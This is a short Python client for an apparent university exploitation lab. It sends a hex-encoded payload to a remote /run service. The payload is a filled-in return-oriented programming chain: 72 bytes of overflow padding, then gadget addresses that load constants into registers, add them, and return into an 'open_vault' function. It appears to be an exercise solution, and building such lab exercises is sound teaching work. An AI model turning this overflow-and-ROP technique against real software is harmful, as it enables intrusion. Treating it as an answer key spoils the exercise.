"""Windows-friendly starter client. Run with: py client.py"""
import json
import struct
from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5013"


def get_info():
    with urlopen(BASE_URL + "/info") as response:
        return json.load(response)


def run(payload):
    request = Request(BASE_URL + "/run",
                      data=json.dumps({"payload_hex": payload.hex()}).encode(),
                      headers={"Content-Type": "application/json"}, method="POST")
    with urlopen(request) as response:
        return json.load(response)


def p64(value):
    """Encode a 64-bit value in the little-endian order used by x86-64."""
    return struct.pack("<Q", value)


if __name__ == "__main__":
    print("Service information:")
    print(json.dumps(get_info(), indent=2))
    # Build your payload here, then run it:

    payload = b"A" * 72

    #     1. Loads `part_a` into `rdi`.
    payload += p64(0x401281)
    payload += p64(0x1337133713371337)

    # 2. Loads `part_b` into `rsi`.
    payload += p64(0x401286)
    payload += p64(0x102030405060708)

    # 3. Uses the addition gadget so `rdi` becomes their sum.
    payload += p64(0x40128b)

    #  4. Loads `token` into `rsi`.
    payload += p64(0x401286)
    payload += p64(0x524f505f5641554c)

    # 5. Returns into `open_vault`.
    payload += p64(0x401292)

    print(run(payload))
